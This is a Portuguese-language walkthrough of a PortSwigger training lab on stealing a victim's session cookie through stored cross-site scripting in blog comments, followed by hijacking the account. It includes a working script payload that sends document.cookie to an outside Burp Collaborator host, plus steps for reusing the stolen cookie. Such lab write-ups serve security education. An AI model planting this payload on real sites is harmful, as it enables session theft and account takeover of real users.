# Lab 14 — Exploiting cross-site scripting to steal cookies

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies  
**Categoria:** XSS

## Objetivo
Roubar o cookie de sessão de um usuário vítima que visualiza comentários do blog, e usar o cookie para acessar a conta dele.

## Vulnerabilidade
Existe uma vulnerabilidade de Stored XSS na seção de comentários. Um bot (simulando um usuário vítima) visualiza os comentários periodicamente. O objetivo é capturar o cookie de sessão do bot via exfiltração para um servidor externo (Burp Collaborator).

## Passos para resolver
1. Abra o Burp Suite e vá para a aba "Collaborator"
2. Clique em "Copy to clipboard" para copiar seu subdomínio Collaborator
3. Acesse um post do blog
4. Submeta um comentário com o payload abaixo (substitua `SEU-COLLABORATOR` pelo seu subdomínio)
5. Aguarde o bot visualizar o comentário
6. No Burp Collaborator, clique em "Poll now" para verificar requisições recebidas
7. Encontre o cookie de sessão (`session=...`) no corpo da requisição recebida
8. No Burp, intercepte uma requisição para o lab e substitua seu cookie pelo cookie roubado
9. Acesse `/my-account` com o cookie da vítima

## Payload
```javascript
<script>
fetch('https://SEU-COLLABORATOR.burpcollaborator.net', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

## Por que funciona
O script é armazenado no banco de dados e executado no navegador do bot quando ele visita o post. `document.cookie` retorna todos os cookies acessíveis via JavaScript para aquele domínio. O `fetch` com `mode: 'no-cors'` envia os cookies para o servidor do atacante sem precisar ler a resposta, bypassando restrições de CORS. O Burp Collaborator registra a requisição HTTP de entrada com o cookie no corpo.
